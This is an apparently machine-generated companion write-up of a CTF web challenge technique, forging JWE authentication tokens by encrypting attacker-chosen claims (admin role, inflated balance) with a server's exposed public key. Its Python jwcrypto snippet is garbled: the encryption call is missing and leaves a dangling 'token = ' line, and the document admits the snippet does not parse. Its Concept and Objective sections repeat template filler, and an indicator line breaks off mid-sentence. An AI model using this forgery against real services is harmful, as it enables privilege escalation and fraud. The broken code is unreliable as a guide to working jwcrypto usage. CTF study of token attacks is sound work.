# CTF Web - JWT & JWE Token Attacks - JWE Token Forgery with Exposed Public Key (UTCTF 2026)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-57AF7454D29CB5AA`
> Repository: ljagiello/ctf-skills
> Original path: ctf-web/auth-jwt.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/auth-jwt.md#jwe-token-forgery-with-exposed-public-key-utctf-2026
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `jwt`
**Platform:** CTF Skills
**Difficulty:** 

## Description

(Break the Bank): Application uses JWE (JSON Web Encryption) tokens instead of JWT. Public RSA key is exposed (e.g., via /api/key, .well-known/jwks.json, or in page source). Server decrypts JWE tokens with its private key — attacker encrypts forged claims with the public key.

## Concept

Apply the documented JWE Token Forgery with Exposed Public Key (UTCTF 2026) technique when a challenge shows the same pattern.

## Objective

Apply the documented JWE Token Forgery with Exposed Public Key (UTCTF 2026) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed. Static parse check: 0/1 snippets parsed; none executed.

## Indicators

- (Break the Bank): Application uses JWE (JSON Web Encryption) tokens instead of JWT. Public RSA key is exposed (e.g., via /api/key, .well-known/jwks.json, or in page source). Server
- JWE Token Forgery with Exposed Public Key (UTCTF 2026)

## Tools

python

## Phases

### analysis: Recognize JWE Token Forgery with Exposed Public Key (UTCTF 2026)

(Break the Bank): Application uses JWE (JSON Web Encryption) tokens instead of JWT. Public RSA key is exposed (e.g., via /api/key, .well-known/jwks.json, or in page source). Server decrypts JWE tokens with its private key — attacker encrypts forged claims with the public key.

### exploitation: JWE Token Forgery with Exposed Public Key (UTCTF 2026)

Apply the documented jwe token forgery with exposed public key (utctf 2026) technique with challenge-specific parameters and inspect the result.

```python
from jwcrypto import jwk, jwe
import json

# 1. Fetch the server's public key
# GET /api/key or extract from JWKS endpoint
public_key_pem = """-----BEGIN PUBLIC KEY-----
MIIBIjANBgkq...
-----END PUBLIC KEY-----"""

# 2. Create JWK from public key
key = jwk.JWK.from_pem(public_key_pem.encode())

# 3. Forge claims (e.g., set balance to 999999)
forged_claims = {
    "sub": "attacker",
    "balance": 999999,
    "role": "admin"
}

# 4. Encrypt with server's public key
token = 
    ,
    recipient=key,
    protected=json.dumps({
        "alg": "RSA-OAEP-256",  # or RSA-OAEP, RSA1_5
        "enc": "A256GCM"         # or A128CBC-HS256
    })
)
forged_jwe = token.serialize(compact=True)
# 5. Send forged token as cookie/header
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-web/auth-jwt.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/auth-jwt.md#jwe-token-forgery-with-exposed-public-key-utctf-2026

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
